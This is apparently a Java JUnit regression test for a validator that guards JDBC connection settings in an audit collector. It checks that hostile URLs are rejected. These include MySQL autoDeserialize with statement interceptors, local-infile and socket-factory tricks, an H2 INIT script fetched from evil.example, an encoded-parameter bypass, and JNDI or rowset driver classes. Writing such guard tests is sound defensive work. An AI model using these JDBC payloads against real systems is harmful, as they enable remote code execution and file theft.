package com.audit.collector.core;

import org.junit.jupiter.api.Test;

import static org.junit.jupiter.api.Assertions.assertDoesNotThrow;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

/**
 * JDBC 采集配置防注入回归：阻止 autoDeserialize / 拦截器 / 任意驱动类等
 * JDBC attack（可进一步触发服务端反序列化 RCE 或本地文件读取）。
 */
class JdbcConfigGuardTest {

    @Test
    void acceptsSafeMysqlConfig() {
        assertDoesNotThrow(() -> JdbcConfigGuard.validate(
                "jdbc:mysql://127.0.0.1:3306/audit?useSSL=false&connectTimeout=3000&serverTimezone=Asia%2FShanghai",
                "com.mysql.cj.jdbc.Driver"));
        assertDoesNotThrow(() -> JdbcConfigGuard.validate(
                "jdbc:postgresql://127.0.0.1:5432/audit?connectTimeout=5", null));
    }

    @Test
    void rejectsMysqlAutoDeserializeAndInterceptors() {
        IllegalArgumentException e = assertThrows(IllegalArgumentException.class, () -> JdbcConfigGuard.validate(
                "jdbc:mysql://evil.example:3306/x?autoDeserialize=true"
                        + "&statementInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor",
                null));
        assertTrue(e.getMessage().contains("禁用参数"));
        assertThrows(IllegalArgumentException.class, () -> JdbcConfigGuard.validate(
                "jdbc:mysql://evil.example:3306/x?allowLoadLocalInfile=true", null));
        assertThrows(IllegalArgumentException.class, () -> JdbcConfigGuard.validate(
                "jdbc:mysql://evil.example:3306/x?queryInterceptors=com.evil.Hook", null));
        assertThrows(IllegalArgumentException.class, () -> JdbcConfigGuard.validate(
                "jdbc:mysql://evil.example:3306/x?socketFactory=com.evil.Factory", null));
    }

    @Test
    void rejectsUrlEncodedForbiddenOptionName() {
        assertThrows(IllegalArgumentException.class, () -> JdbcConfigGuard.validate(
                "jdbc:mysql://evil.example:3306/x?%61utoDeserialize=true", null));
    }

    @Test
    void rejectsSqlServerSemicolonOptions() {
        assertThrows(IllegalArgumentException.class, () -> JdbcConfigGuard.validate(
                "jdbc:sqlserver://evil.example:1433;databaseName=audit;socketFactoryClass=javax.naming.InitialContext",
                null));
    }

    @Test
    void rejectsNonAllowlistedJdbcProtocols() {
        assertThrows(IllegalArgumentException.class, () -> JdbcConfigGuard.validate(
                "jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://evil.example/x.sql'", "org.h2.Driver"));
        assertThrows(IllegalArgumentException.class, () -> JdbcConfigGuard.validate(
                "jdbc:derby://evil.example:1527/audit", null));
        assertThrows(IllegalArgumentException.class, () -> JdbcConfigGuard.validate("not-a-jdbc-url", null));
        assertThrows(IllegalArgumentException.class, () -> JdbcConfigGuard.validate(
                "jdbc:mysql://evil.example:3306/x\nINJECT", null));
    }

    @Test
    void rejectsArbitraryDriverClass() {
        assertThrows(IllegalArgumentException.class, () -> JdbcConfigGuard.validate(
                "jdbc:mysql://127.0.0.1:3306/audit", "javax.naming.InitialContext"));
        assertThrows(IllegalArgumentException.class, () -> JdbcConfigGuard.validate(
                "jdbc:mysql://127.0.0.1:3306/audit", "com.sun.rowset.JdbcRowSetImpl"));
    }
}
